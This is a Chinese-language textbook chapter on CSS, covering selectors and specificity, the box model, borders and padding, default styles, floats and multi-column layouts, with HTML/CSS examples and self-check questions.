另外，如果你仔细看一下我们飞盘页面标题的所需外观，它们在蓝色背景上使用白色文本；你可能会认为我们应该创建一个设置这些颜色的 h2 样式。但如果我们这样做，蓝色背景将延伸到整个页面；所需的外观是蓝色仅出现在文本本身后面。实现此效果的方法是将标题文本包装在 span 元素中，并将颜色样式应用于 spans。

```html
<h2>
<span class="announcement">Annual Members Meeting</span>
</h2>
<p>
<span class="firstword">The</span> Annual Members Meeting of the
Ultimate Players Association will take place on Sunday, January 20, ...
</p>
.announcement {
background-color: blue;
color: white;
}
.firstword {
font-size: 32pt;
}
```

![](img/b9238616310716971170a44e5b96fc70_111_0.png)

示例 4.2 内联文本跨度

### 4.1.3 CSS 上下文选择器

假设你有一个无序列表（ul），里面充满了与终极飞盘相关的新闻事件（每个由 li 表示）。你决定想要为每个事件应用特定样式，例如黄色背景色和粗体字体。你不希望在页面上的每个 li 上使用此样式，只希望在这个特定列表中的每个事件上使用。

实现这一点的一种方法是创建一个 CSS 类并将其应用于列表中的每个项目，如下例所示。这不是一个理想的解决方案，因为列表中可能有大量项目，将样式应用于每个项目会既麻烦又冗余。

```html
<ul>
<li class="newsitem">Ultimate frisbee declared an Olympic sport!</li>
<li class="newsitem">George W. Bush hit by frisbee, hospitalized!</li>
<li class="newsitem">Frisbee catches dog!</li>
<li class="newsitem">Study: Frisbee players more wealthy, virile!</li>
</ul>
```

![](img/b9238616310716971170a44e5b96fc70_111_1.png)

示例 4.3 冗余的类属性（不要这样做！）

**上下文选择器**
仅应用于位于另一个特定元素内部的元素的 CSS 规则。

解决此问题的更好方法是在整个 ul 列表上放置一个类，然后使用 CSS 仅定位该列表内的 li 项目。我们可以通过使用上下文选择器来做到这一点，上下文选择器是仅在元素位于另一个元素内部时才定位该元素的选择器。上下文选择器的语法如示例 4.4 所示。





### 示例 4.4 上下文选择器的语法模板

浏览器处理此类 CSS 规则时，会先查找页面上与外部选择器匹配的元素，然后在其中查找与内部选择器匹配的元素。这种上下文选择器也称为后代组合器，因为它匹配外部选择器的任何后代。示例 4.3 代码的改进版本显示在示例 4.5 中。

```
outerSelector innerSelector {
    property: value;
    property: value;
    ...
    property: value;
}
```

```html
<ul class="newslist">
    <li>Ultimate frisbee declared an Olympic sport</li>
    <li>George W. Bush hit by frisbee, hospitalized</li>
    <li>Frisbee catches dog</li>
    <li>Study: Frisbee players more wealthy, virile</li>
</ul>
```

```css
.newslist li {
    background-color: yellow;
    font-weight: bold;
}
```

![](img/b9238616310716971170a44e5b96fc70_112_0.png)

### 示例 4.5 上下文选择器

现在假设我们希望我们的终极飞盘新闻项目使用之前的样式，但如果某个新闻项目有自己的子列表，我们不希望子列表具有该样式。对于这种情况，可以创建一个直接上下文选择器，它只匹配直接位于外部元素内部的内部元素（而不是嵌套在外部元素内部多层的元素）。直接上下文选择器也称为子组合器，因为它针对外部选择器的直接子元素。直接上下文选择器是通过在外部选择器和内部选择器之间放置 > 字符来创建的。语法显示在示例 4.6 中。示例 4.7 中的 HTML 和 CSS 代码显示了一组使用直接上下文选择器的嵌套列表。

```
outerSelector > innerSelector {
    property: value;
    ...
    property: value;
}
```

### 示例 4.6 直接上下文选择器的语法模板

```html
<ul class="newslist">
<li>Ultimate frisbee declared an Olympic sport</li>
<li>George W. Bush hit by frisbee, hospitalized</li>
<li>Frisbee catches dog</li>
<li>Study results on Frisbee players:
<ul>
<li>more wealthy</li>
<li>better looking</li>
<li>more virile</li>
</ul>
</li>
</ul>
```

```css
li {
background-color: cyan;
font-weight: normal;
}
.newslist > li {
background-color: yellow;
font-weight: bold;
}
```

![](img/b9238616310716971170a44e5b96fc70_113_0.png)

### 示例 4.7 直接上下文选择器

使用 * 作为通配符来指定任何元素也是合法的。这最常与上下文选择器一起使用。例如，如果你有一个 id 为 banner 的 div，并且希望给该 div 内的每个元素添加黑色边框（但不给 div 本身添加此类边框），可以这样写：

```css
div#banner * {
border: 2px solid black;
}
```

还有一种上下文选择器：兄弟选择器。通过用 + 分隔两个选择器，只有当第一个元素是第二个元素的紧邻兄弟时，才会应用样式属性。使用 ~ 而不是 + 将针对任何兄弟元素，而不仅仅是紧邻的兄弟元素。示例 4.8 显示了兄弟选择器的一般语法。（作者很少使用兄弟选择器。）

```css
selector1 + selector2 {
property: value;
...
property: value;
}
```

```css
selector1 ~ selector2 { ... }
```

### 示例 4.8 兄弟选择器的语法模板

## 特异性与冲突

在上一章中，我们提到当样式规则冲突时，浏览器会应用各种优先级规则。当你的 CSS 文件中包含类选择器、ID 选择器和上下文选择器时，情况会复杂得多。请考虑示例 4.9 中显示的 HTML 和 CSS 代码。所有规则都适用于显示的段落，并且它们都相互冲突。哪一个会被使用？

```html
<div id="top">
 <p class="new">Where do I go?</p>
</div>
```

```css
div p { text-align: left; }
#top > p { text-align: center; }
p { text-align: right; }
.new { text-align: justify; }
```

![](img/b9238616310716971170a44e5b96fc70_114_0.png)

### 示例 4.9 CSS 特异性与冲突

答案是，在这种情况下第二条规则“获胜”，因为它被认为是最具体的。CSS 应用规则的 _特异性_ 来决定当两条或多条规则冲突时哪一条应该获胜。每条规则的整体选择器根据以下大约规则获得一个分数。如果存在冲突，分数最高的规则获胜。

> **特异性**
> 规则与给定元素匹配的紧密程度；用于在发生冲突时决定使用哪条规则。

- 规则中提到的任何 HTML 元素得 1 分。
- 规则中提到的任何类得 10 分。
- 规则中提到的任何 ID 得 100 分。

根据这些规则，我们在表 4.2 中显示了几个选择器的特异性分数。

| CSS 选择器 | 特异性 |
| :--- | :--- |
| p | 1（一个 HTML 元素选择器） |
| div > p | 2（两个元素选择器） |
| .banner | 10（一个类选择器） |
| p.banner | 11（一个元素和一个类选择器） |
| div.box > p | 12（两个元素和一个类选择器） |
| div.box > p.banner | 22（两个元素和两个类选择器） |
| #logo | 100（一个 ID 选择器） |
| body #logo .box p.banner | 122（一个 ID 选择器，两个类，两个元素） |

### 表 4.2 特异性示例

大多数 Web 程序员并没有将所有这些特异性规则都记下来。我们只是模糊地记得，ID 非常具体，因为它们针对单个元素，因此带有 ID 的规则通常会获胜。类也相当具体，因为带有类 "foo" 的段落比所有段落整体要少见。但类显然不如 ID 具体，因为一个类可以应用于多个元素。而普通旧元素则是最不具体的规则。因此，这些规则是有道理的。上一章中显示的规则在这里仍然适用：如果给出两个相同选择器的规则，或者两个相同特异性的规则应用于同一元素，则最后声明的规则获胜。要对此主题进行幽默的了解，请查看 Web 设计师 Andy Clarke 的页面 CSS Specificity Wars，该页面使用 Star Wars 角色来表示不同级别的特异性，很好地解释了所有这些内容，链接在本章末尾的参考资料部分中。

## 自我检查

- 1. div 和 span 有什么区别？以下每种情况哪个更合适？
  - a) 每行开头的几个词代表电影标题。我们希望给它们着色并使用不同的字体。
  - b) 页面中每三个段落构成关于某位作者的一个章节。
  - c) 我们新闻快讯中的某些词非常重要。我们希望用粗体样式和红色来强调它们。

- 2. 哪条 CSS 规则更通用（可能匹配页面上更多元素）：
  - a) element1 element2
  - b) element1 > element2

- 3. 下面每个元素将使用什么颜色（前景色和背景色）？

```html
<body>
<p>
I'm a paragraph; what color am I?
</p>

<div class="central">
<p>
I'm another paragraph; what color am I?
</p>
<ul>
<li>I'm a list item; what color am I?</li>
</ul>
</div>
</body>
```

```css
body {
background-color: yellow;
color: blue;
}
body > p, ul {
color: red;
}
.central > li {
color: green;
}
.central p, .central, ul .central li {
background-color: cyan;
}
```

## 4.2 布局简介

浏览器为页面使用标准布局。块级元素（如 p 和 h1）按其在文档中出现的顺序从上到下排列。每个新块级元素都会导致换行。块级元素的宽度等于浏览器中的整个页面宽度。块级元素的高度仅足以容纳其文本和内容。在块级元素内，内联元素和文本从左到右、从上到下流动，根据需要换行（某些元素如 pre 中除外）。图 4.4 说明了块级元素、内联元素和页面的各种布局。

```html
<body>
<h1>...</h1>
<h2>...</h2>
<p>...</p>
<h2>...</h2>
<p>...</p>
<p>...</p>
</body>
```

![](img/b9238616310716971170a44e5b96fc70_116_0.png)

```html
<p>
Today, <em>24 hrs only!</em>,
blowout sale! See our <a
href="products.html">
Products</a> page for info.
</p>
```

![](img/b9238616310716971170a44e5b96fc70_116_1.png)

一个整体页面

![](img/b9238616310716971170a44e5b96fc70_116_2.png)

图 4.4 块级元素布局





## 4.2.1 CSS 框模型

控制页面元素大小、形状、间距、边框和外边距的一组规则。

统称为 CSS 框模型的一组规则描述了 HTML 元素所占据的矩形区域。W3C CSS 规范（位于 http://www.w3.org/TR/REC-CSS2/visuren.html）详细说明了存在的盒子类型以及如何操作布局。W3C 网站阅读起来有点长，但对各种布局规则非常全面。主要思想是每个元素的布局由以下部分组成：

- 元素的实际内容区域
- 元素周围的边框
- 内容与边框之间的内边距（位于边框内部）
- 边框与其他内容之间的外边距（位于边框外部）

![](img/b9238616310716971170a44e5b96fc70_117_0.png)

可以将元素的盒子视为只包含一个单元格的 HTML 表格。图 4.5 总结了浏览器赋予页面中每个元素的盒子。

屏幕上元素的真实总宽度和总高度如下：

- 宽度 = 内容宽度 + 左/右内边距 + 左/右边框 + 左/右外边距
- 高度 = 内容高度 + 上/下内边距 + 上/下边框 + 上/下外边距

许多新手 Web 开发者难以记住内边距和外边距的区别。这里有一个记忆法：你吃的食物越多，肚子里的内边距就越多。内边距位于边框内部，而外边距位于边框外部。

## 边框

每个元素都可以有一个称为边框的周围线。元素的四个边都可以接受边框：顶部、底部、左侧和右侧。边框具有：

- 厚度，以 px、pt、em、% 或一般宽度（thin、medium 或 thick）指定
- 样式，为以下之一：none、hidden、dotted、dashed、double、groove、inset、outset、ridge 或 solid
- 颜色（如前面为文本和背景颜色所指定的方式）

使用各种与边框相关的 CSS 属性，您可以为四个边框区域中的任何或全部区域指定上述三项中的任何或全部。

| 属性 | 含义 |
| :--- | :--- |
| border | 所有四个边框的所有属性 |
| border-color, border-width, border-style | 所有四个边框的颜色/厚度/样式 |
| border-bottom, border-left, border-right, border-top | 底部/左侧/右侧/顶部边框的所有属性 |
| border-bottom-color, border-bottom-style, border-bottom-width, border-left-color, border-left-style, border-left-width, border-right-color, border-right-style, border-right-width, border-top-color, border-top-style, border-top-width | 特定边框边的特定属性 |
| border-collapse | 设置表格边框是合并为单个边框还是分离（默认） |
| border-radius, border-top-left-radius, border-top-right-radius, border-bottom-left-radius, border-bottom-right-radius | 圆角边框 |

### 表 4.3 边框 CSS 属性

每个边的边框属性可以单独设置，也可以作为一组设置。如果省略某些属性，它们将获得默认值（例如，以下示例中的 border-bottom-width）。示例 4.10 设置了二级标题的多个边框属性。

```html
<h2>I'm HEADING your way!</h2>
```

```css
h2 {
    border: 5px solid red;
    border-left: thick dotted #cc0088;
    border-bottom-color: rgb(0, 128, 128);
    border-bottom-style: double;
}
```

![](img/b9238616310716971170a44e5b96fc70_119_0.png)

### 示例 4.10 边框

CSS3 引入了新的 border-radius 属性，允许您为页面上的元素添加圆角。（旧版浏览器不支持此功能。）您可以为所有边框设置圆度，或使用特定属性来控制元素四个角的圆度。圆度可以指定为单个值，也可以指定为一对值，分别表示水平和垂直圆度。示例 4.11 演示了圆角边框。

```css
p {
    border: 3px dashed black;
    border-radius: 10px;
    border-bottom-right-radius: 80px 40px;
}
```

![](img/b9238616310716971170a44e5b96fc70_119_1.png)

### 示例 4.11 圆角边框

在 HTML 章节的表格部分中，我们提到除了设置表格元素的 border 属性之外，还有更好的方式来设置表格边框样式。上述所有 CSS 属性都可用于为表格和表格单元格添加边框。其中有一个属性专门适用于表格：border-collapse。默认情况下，如果表格及其内部单元格都有边框，您将看到双边框，如示例 4.12 所示。border-collapse 将表格边框合并为一个边框，如示例 4.13 所示。

```css
table, td, th {
    border: 2px solid black;
}
```

| 饮料 | 咖啡因 (mg) |
| :--- | :--- |
| 煮制咖啡 | 80 - 135 |
| 煮制茶 | 60 |

### 示例 4.12 带边框的表格

```css
table, td, th {
    border: 2px solid black;
    border-collapse: collapse;
}
```

| 饮料 | 咖啡因 (mg) |
|---|---|
| 煮制咖啡 | 80 - 135 |
| 煮制茶 | 60 |

### 示例 4.13 边框合并的表格

CSS3 引入了一个名为 box-shadow 的新属性，它在元素内容区域下方产生模糊阴影。盒子阴影有点像模糊边框，因此我们在此介绍它。

| 属性 | 含义 | 值 |
|---|---|---|
| box-shadow | 元素下方的投影 | 阴影的水平和垂直偏移的两个大小（px、pt、em、%），第三个大小用于模糊大小，后跟可选颜色和可选 inset 用于内部阴影 |

示例 4.14 演示了带有阴影的多个元素。盒子阴影由多个值指定。前两个值是水平和垂直偏移（相对于原始元素向右和向下移动阴影区域的量）。这些偏移可以为负数，分别表示向左或向上移动。接下来是“模糊大小”，指示阴影应从纯色逐渐淡出到其背后的背景的程度。在三个大小之后是可选颜色值，指定方式与我们指定 color 或 background-color 属性相同（例如 red 这样的名称、#ff0000 这样的十六进制代码、RGB 代码等）。最后，在颜色之后，您可以选择写入单词 inset 以指示阴影应发生在元素内部而不是外部，如示例中 h1 的样式所示。在大多数情况下，通常的外部阴影看起来更好，因此您不需要指定 inset。

```css
p {
    border: 1px dotted black;
    box-shadow: 10px 10px 5px gray;
}

h1 {
    box-shadow: 20px 20px 10px gray inset;
}
```

![](img/b9238616310716971170a44e5b96fc70_120_0.png)

### 示例 4.14 带阴影的盒子 (CSS3)

## 内边距

| 属性 | 含义 |
|---|---|
| padding | 四个边的内边距 |
| padding-bottom, padding-left, padding-right, padding-top | 特定边的内边距 |

### 表 4.4 内边距 CSS 属性

内边距在元素的内联内容与其边框之间提供空白空间。与边框一样，内边距可以应用于以下四个区域中的任何一个：底部、左侧、右侧和顶部。内边距仅指定为大小，使用标准 CSS 大小单位，如 px、pt、em 或 %。示例 4.15 为多个元素设置了内边距。请注意，内边距位于元素边框内部，并共享元素的背景颜色。

```html
<h1>This is an h1</h1>
<h1>This is another h1</h1>
<h2>This is an h2</h2>
<h3>This is an h3</h3>
<h3>This is another h3</h3>
```

```css
h1 { padding: 1em; background-color: yellow; border: 3px solid black; }
h2 { padding: 0em; background-color: #8BFFB8; }
h3 { padding-left: 200px; padding-top: 30px; background-color: fuchsia; }
```

![](img/b9238616310716971170a44e5b96fc70_121_0.png)

### 示例 4.15 内边距

| 属性 | 含义 |
| :--- | :--- |
| margin | 四个边的外边距 |
| margin-bottom, margin-left, margin-right, margin-top | 特定边的外边距 |

### 表 4.5 外边距 CSS 属性

外边距在相邻元素之间提供分离。与内边距一样，外边距指定为大小，可以设置在元素的任何或全部四个边上。示例 4.16 设置了多个外边距。请注意，外边距位于元素外部，因此始终是透明的；它们不包含元素的背景颜色。

```html
<p>This is the first paragraph</p>
<p>This is the second paragraph</p>
```

```css
p {
 margin: 2em;
 background-color: yellow;
}
```

这是第一个段落

这是第二个段落

### 示例 4.16 外边距

如果您没有显式设置，许多块级元素已经获得默认外边距。例如，许多浏览器将段落和列表渲染为大约 1em 的顶部和底部外边距。

关于外边距的一个细微之处是，整个网页 body 通常有自己的外边距。一个常见的需求是创建一个内容从页面顶部/左侧角开始紧贴的页面。为此，请创建一个以 body 为选择器的样式，将外边距宽度设置为 0px。

> 外边距合并
> 合并的垂直外边距。

当一个块级元素出现在另一个下方时，两个元素的顶部和底部外边距会合并，这种现象称为外边距合并。它们的共享外边距是两个单独外边距中较大的那个。

90年代的一种经典 Web 编程技巧（遗憾的是今天仍在使用）是使用“间隔”图像来实现元素之间的水平或垂直分离。这种技巧源于 CSS 尚不成熟的时代，当时使用外边距来间隔元素并不容易。

> 不要当新手
> 避免使用间隔图像

其想法是创建一个微小的不可见 GIF 图像，然后将其放置在页面上，但在 HTML 中使用不同的宽度和高度属性。这样做会导致浏览器在周围元素之间绘制该大小的不可见间隙。示例 4.17 展示了这种糟糕的技术。





```
<!-- a spacer image of 200px between two other images -->
<img src="images/smiley.png" alt="smiley face" />
<img src="images/pixel.gif" width="200" height="1" alt="spacer" />
<img src="images/puppy.jpg" alt="cute puppy" />
```

![](img/b9238616310716971170a44e5b96fc70_123_0.png)

## 示例 4.17 使用间距图片（不良风格）

当今我们回首往事，对这种极其糟糕的 hack 感到羞愧。正确的做法是在一张图片的一侧设置 200px 的外边距，以将其与另一张图片分开。示例 4.18 中的代码看起来相同，但风格好得多。

```
<img src="images/smiley.png" alt="smiley face" />
<img id="puppy" src="images/puppy.jpg" alt="cute puppy" />

#puppy {
 margin-left: 200px;
}
```

## 示例 4.18 使用CSS边距间距图片（更好的风格）

## 4.2.2 默认样式

即使你没有在页面上显式定义任何样式，页面也有各种默认样式会被应用。例如，段落之间会有一点垂直外边距，标题会以较大的粗体字体显示。表 4.6 列出了应用于每个页面的最常见默认样式，除非被你自己的 CSS 样式覆盖。

| HTML 标签 | 默认样式 |
| :--- | :--- |
| body | margin: 8px; |
| p, blockquote, ul, ol, dl, fieldset, form, b | margin: 1.12em 0; |
| blockquote | margin-left: 40px; margin-right: 40px; |
| h1, h2, h3, h4, h5, h6, strong | font-weight: bold; |
| h1 | font-size: 2em; margin: 0.67em 0; |
| h2 | font-size: 1.5em; margin: 0.75em 0; |
| h3 | font-size: 1.17em; margin: 0.83em 0; |
| h4 | font-size: 1em; margin: 1.12em 0; |
| h5 | font-size: 0.83em; margin: 1.50em 0; |
| h6 | font-size: 0.75em; margin: 1.67em 0; |
| cite, em, var, address, i | font-style: italic; |
| pre, code, tt, kbd, samp | font-family: monospace; |
| ol, u, dd | margin-left: 40px; |
| ins, u | text-decoration: underline; |
| table | border-spacing: 2px; |
| th | font-weight: bold; text-align: center; |

表 4.6 HTML标签的默认样式

一些 Web 开发者不喜欢依赖默认样式，因为它们有时会因浏览器而异。因此，他们提供一个 *重置样式表*，显式设置上述所有内容以及任何其他所需的默认值。有关更多信息，请参见本章的参考资料部分。

## 4.2.3 使用Firebug查找盒模型问题

我们推荐使用 Firefox 进行 Web 开发，如果你使用 Firefox 进行 Web 编程，那么你必须安装 Firebug。这是一个功能极其强大的插件，除了许多其他功能外，它还允许你“检查”任何页面的代码，以查看其盒模型的可视化布局、所有 CSS 属性，并通常了解你想了解的屏幕上内容的任何信息。它是回答“为什么我的页面看起来是这样？”这类问题的一个非凡工具。

![](img/b9238616310716971170a44e5b96fc70_124_0.png)

图 4.6 使用Firebug检查元素

查找盒模型问题的最快方法是在 Firefox 中右键单击元素并选择“检查元素”，如图 4.6 所示。你将在左侧看到 HTML，在右侧看到应用于该元素的 CSS 样式。检查这些样式，确保你期望的样式都存在。如果元素的大小或位置不正确，请单击右侧 Firebug 的“布局”选项卡，以查看元素的大小和形状，包括其内边距和外边距、每个区域的彩色高亮显示以及一个方便的标尺叠加层，如图 4.7 所示。

![](img/b9238616310716971170a44e5b96fc70_125_0.png)

Firebug 是 Web 开发的绝佳工具。从 http://www.getfirebug.com/ 安装它。
（撰写本文时，Google Chrome 现在包含一个与 Firebug 非常相似的内置工具，可以通过基本相同的说明来使用。其他浏览器也可能包含类似工具。）

## 自我检查

- 4. 如果你为元素指定宽度为 10em，内边距为 2em，边框宽度为 1em，外边距为 1em，那么该元素占用的总水平空间是多少？
- a) 10em
- b) 12em
- c) 14em
- d) 16em
- e) 18em
- f) 20em

- 5. 外边距和内边距有什么区别？

- 6. 考虑以下 HTML/CSS 代码：
  <div> <p>Hello there</p> </div>
  div {
   border: 5px solid black;
   padding: 1em;
   }
  p {
   background-color: blue;
   border: 5px solid red;
   color: white;
   margin: 1em;
   padding: 4em;
   }

以下哪项最符合代码在浏览器中呈现的外观？

- a) [图表：一个大方形轮廓包含一个较小的深色矩形，带有文本 'hello there']

- b) [图表：一个紧贴文本 'hello there' 的方形轮廓]

- c) [图表：一个大方形轮廓包含一个大的深色矩形，带有文本 'hello there']

## 4.3 浮动元素

有时，浏览器的正常布局根本无法按你想要的方式定位元素。例如，你可能希望有多列文本。你可能希望页面一侧有一张图片，文字环绕其周围。你可能希望有一个包含有用链接的侧边栏。这些布局都无法通过我们迄今所见的 CSS 属性来实现。在接下来的章节中，我们将学习浮动布局，它们正好适用于这类情况。

| 属性 | 含义 | 值 |
| :--- | :--- | :--- |
| width | 设置元素内容区域的宽度 | 尺寸（px, pt, %, em） |

在讨论浮动布局之前，我们必须提及 CSS width 属性。通常，块级元素的宽度等于整个页面宽度。但如果你通过设置 width 属性值来指定其他宽度，就可以控制该元素及其内容在浏览器中显示的宽度。width 属性仅适用于块级元素和 img 元素；对于其他内联元素会被忽略。示例 4.50 演示了两个设置了宽度的元素。

```
<p id="ex1">I am the very model of a modern Major-General.</p>
<p id="ex2">I've information vegetable, animal, and mineral.</p>

#ex1, #ex2 {
  border: 2px solid black;
  width: 12em;
}
#ex2 {
  text-align: right;
}
```

![](img/b9238616310716971170a44e5b96fc70_127_0.png)

## 示例 4.19 元素宽度

请注意，如果 text-align 设置为 right，则会使元素内的文本右对齐，但元素本身仍位于页面左侧。我们可以使用适当的左外边距和右外边距来右对齐整个 div。我们在此提及 width 属性是因为它在创建浮动布局时非常重要。

## 4.3.1 float 属性

| 属性 | 含义 | 值 |
| :--- | :--- | :--- |
| float | 是否将定位“浮动”以将此元素从正常内容流中提取 | left, right, none（默认） |

CSS float 属性将元素从正常内容流中提起，并将其移动到页面的左侧或右侧边缘，在那里它悬浮或浮动于其他内容之上。附近元素的文本会根据需要环绕浮动元素。

浮动元素的垂直位置与它在页面上原本的位置相同。其水平位置与文档的左侧或右侧边缘齐平。如果浮动元素包含在另一个块级元素中，则它会相对于该元素的边缘浮动。如果你希望它距离边缘有一段距离，可以在浮动元素上设置外边距。无法将内容浮动在页面中央，只能浮动到左侧或右侧边缘，这对初学者 Web 开发者来说可能令人沮丧。

**浮动元素**
被从正常页面布局中提取并放置在页面或其包含元素的最左侧或最右侧边缘的元素。

浮动元素非常适合你希望“悬停”在页面一侧且有多行文本环绕其周围的元素。示例 4.20 演示了一个浮动元素，图 4.8 显示了浏览器中将产生的布局草图。

```
<div id="sidebar">...</div>
<h1>...</h1>
<p>...</p>
<p>...</p>

#sidebar {
    float: right;
}
```

![](img/b9238616310716971170a44e5b96fc70_128_0.png)

许多新手 Web 程序员不理解浮动与对齐之间的区别。他们决定，如果想要某物在页面右侧，就应该始终将其右浮动。但浮动比简单的对齐更为激进。浮动元素被从文档的正常块流中移除；其他块级元素会围绕浮动元素并在其下方进行布局，在布局目的上忽略它。但这些块级元素内的内联内容会尊重浮动元素并整齐地环绕其周围。经验法则是，如果你只是想要某物在页面左侧或右侧，请对齐它。如果你希望它悬停在页面的一侧且有其他内容环绕其周围，请浮动它。

通常我们浮动块级元素，例如 div，事实上，当任何元素被浮动后，它随后被视为块盒。这意味着它可以有宽度设置和水平外边距，不像大多数内联内容。经常被浮动的一个内联元素是 img，它会产生一个与多行文本部分并排的悬停图片。这也避免了将高图片与大量较短的邻近文本内联放置的麻烦。示例 4.21 演示了一个浮动图片。





```html
<p>
<img class="hovericon" src="images/boris.png" alt="Boris" />
Boris Sadigov (born July 30, 1972) is a fictional Uzbekistan journalist played by British-Jewish comedian Sasha Von Neumann. He is the main character portrayed in the controversial and successful film Boris: Culinary Learnings of America for Make Money to Glorious Nation of Uzbekistan. Boris ...
</p>
```

```css
img.hovericon {
float: right;
width: 138px;
}
```

![](img/b9238616310716971170a44e5b96fc70_129_0.png)

Boris Sadigov（生于 1972 年 7 月 30 日）是由英裔犹太喜剧演员 Sasha Von Neumann 饰演的虚构乌兹别克斯坦记者。他是有争议且成功的电影《Boris：为了赚钱让乌兹别克斯坦荣耀而学习美国烹饪》中的主要角色。Boris

### 示例 4.21 浮动图像

如果浮动块级元素包含冗长的行内内容，则应设置 width 属性值来限制其宽度。如果未指定宽度，浮动元素的内容将占据页面宽度的 100%，内容将无法围绕它环绕。图 4.9 显示了多个浮动元素，其中一些设置了宽度，一些没有。请注意，第二段虽然浮动但未设置宽度，占据了页面宽度的 100%。

![](img/b9238616310716971170a44e5b96fc70_129_1.png)

### 图 4.9 带宽度的浮动元素

### 4.3.2 clear 属性

| 属性 | 含义 | 值 |
|---|---|---|
| clear | 是否将此元素移至文档中任何先前浮动元素之下 | left, right, both, none（默认） |

clear 属性禁止任何浮动元素与其他元素重叠。通过将 clear 设置为 left，可将此元素放置在任何左浮动元素之下；通过将 clear 设置为 right，可将其放置在任何右浮动元素之下；通过将 clear 设置为 both，可将其放置在任一侧的浮动元素之下。示例 4.22 展示了一个清除的元素，图 4.10 显示了生成的页面布局。

### 示例 4.22 清除

```html
<div id="sidebar">...</div>
<h1>...</h1>
<p id="section2">...</p>
<p>...</p>
```

```css
#sidebar {
  float: right;
}
#section2 {
  clear: right;
}
```

![](img/b9238616310716971170a44e5b96fc70_130_0.png)

图 4.10 清除（输出）

clear 的效果是该元素将出现在任何先前浮动内容之下，而非并排显示。这相当于在说：“停止浮动，我要下车！”示例 4.23 展示了一个浮动图像和一个清除的标题。请注意，黄色的“我的星宿冲刺粉丝网站”文本会下移至角色图像下方，如果没有 clear 设置，则不会这样做。

### 示例 4.23 带清除的标题

```html
<p> <img class="hoveringicon" src="images/starhome.png" alt="starhome" />
Starhome Sprinter is a Flash animated Internet cartoon. It mixes
surreal humour with references to 1980s and 1990s pop culture,
notably video games, classic television and popular music.
</p>
```

```html
<h2>My Starhome Sprinter Fan Site</h2>
```

```css
img.hoveringicon {
  float: left;
  margin-right: 1em;
}
h2 {
  clear: left;
  background-color: yellow;
}
p {
  background-color: fuchsia;
}
```

![](img/b9238616310716971170a44e5b96fc70_131_0.png)

Starhome Sprinter 是一部 Flash 动画网络卡通。它将超现实幽默与对 1980 年代和 1990 年代流行文化的引用相结合，尤其是电子游戏、经典电视和流行音乐。

我的星宿冲刺粉丝网站

### 示例 4.23 带清除的标题

### 4.3.3 使浮动元素适应

浮动元素的一个令人烦恼之处在于，由于它们被提升出正常文档流，因此不会影响包含它们的块级元素的宽度或高度。换句话说，如果在一个没有太多其他内容的块级元素内放置一个高大的浮动元素，该浮动元素可能会悬垂超过包含它的块级元素的底部边缘。

如果我们从示例 4.23 中移除已清除的 h2，就可以看到这个问题。示例 4.24 对代码进行了此修改。请注意，图像悬垂在包含它的 div 的黑色边框下方。这可能不是作者预期的外观。我们更希望边框向下延伸以包围浮动图像。

### 示例 4.24 不适配的浮动图像

```html
<div id="main">
<p>
<img class="hoveringicon" src="images/starhome.png" alt="starhome" />
Starhome Sprinter is a Flash animated Internet cartoon. It mixes
surreal humour with references to 1980s and 1990s pop culture. It mixes
notably video games, classic television and popular music.
</p>
<p>Starhome's theme song says, "Everyperson! Everyperson!"</p>
</div>
```

```css
img.hoveringicon {
float: left;
margin-right: 1em;
}
#main {
border: 2px solid black;
}
```

![](img/b9238616310716971170a44e5b96fc70_132_0.png)

解决此问题的一个变通方法是在主部分底部放置一个最终空元素，并为其设置合适的 clear 值。这将导致 div 向下扩展其高度，足以容纳浮动图像及其下方的空元素。然而，这是一种不良做法，因为带有 clear 属性的元素完全是为了布局目的而添加到页面中，没有语义价值。

| 属性 | 含义 | 值 |
| :--- | :--- | :--- |
| overflow | 当元素内容大于元素本身时采取的操作 | visible（默认）, hidden, scroll, auto |

更好的变通方法是使用 CSS overflow 属性。该属性指定当元素内容过大时元素应采取的操作。本质上，该属性用于启用和禁用文本框和高 div 等元素上的滚动条。但在此情况下，它也可用于告诉浏览器不要让浮动内容悬垂在元素底部。

通过将外部 div 的 overflow 属性设置为 hidden 或 auto，浏览器会使元素足够大以容纳浮动内容。各种在线教程建议使用 hidden 是最佳选择，因为它与 Internet Explorer 7 等各种网络浏览器兼容性最好。示例 4.25 演示了这一想法。请注意，包围 div 现在足够高，可以容纳整个图像。

```html
<div id="main">
<p>
<img class="hoveringicon" src="images/starhome.png" alt="starhome" />
Starhome Sprinter is ...
</p>
<p>Starhome's theme song says, "Everyperson! Everyperson!"</p>
</div>

img.hoveringicon {
float: left;
margin-right: 1em;
}

#main {
border: 2px solid black;
overflow: hidden;
}
```

![](img/b9238616310716971170a44e5b96fc70_133_0.png)

### 常见错误

页面中出现得太晚的浮动元素

如果在另一个块级元素之后指定浮动内容，它将出现在该元素下方。初次使用 float 属性的 Web 开发者在尝试使浮动元素直接出现在页面上其前一个元素的右侧时会遇到这种情况。请注意，示例 4.26 中的笑脸出现在段落下方。

```html
<div id="main">
This is some text <br /> that spans two lines
<img id="logo" src="images/smiley.png" alt="smiley" />
</div>

#logo { float: right; }
#main { border: 2px solid black; overflow: hidden; }
```

![](img/b9238616310716971170a44e5b96fc70_133_1.png)

即使将两行文本放入段落并为段落设置较小的宽度值，问题仍会发生。正确的修复方法是在 HTML 中先定义徽标图像，再定义文本，以便在浏览器绘制文本之前建立其浮动位置，如示例 4.27 所示。

```html
<div class="main">
<img id="logo" src="images/smiley.png" alt="smiley" />
This is some text <br /> that spans two lines
</div>
```

![](img/b9238616310716971170a44e5b96fc70_134_0.png)

### 示例 4.27 修正浮动图像错误

### 4.3.4 多列布局

当多个元素向同一方向浮动时，它们会水平堆叠。第一个元素最靠近浮动方向（例如，如果所有元素都向右浮动，第一个元素将最靠右）。

这种堆叠可用于创建多列布局的页面。为此，创建多个 div，每个 div 都带有 float 和 width 属性。示例 4.28 演示了这种多列布局。由于列是浮动的，列之后的段落被赋予了 clear 值，以确保其位于列下方。

```html
<div class="column">
Lorem ipsum dolor sit amet, consectetuer adipiscing elit.
Integer pretium dui sit amet felis.
</div>
<div class="column">
Integer sit amet diam. Phasellus ultrices viverra velit.
</div>
<div class="column">
Beware the Jabberwock, my son!
The jaws that bite, the claws that catch!
</div>
<p id="aftercolumns">
I am the text that follows the columns.
This is some really important text.
You had better read it if you know what's good for you.
</p>
```

```css
div, p {
 border: 2px solid black;
}
.column {
 float: right;
 width: 25%;
}
#aftercolumns {
 background-color: yellow;
 clear: both;
}
```





## 示例 4.28 多列布局

![](img/b9238616310716971170a44e5b96fc70_135_0.png)

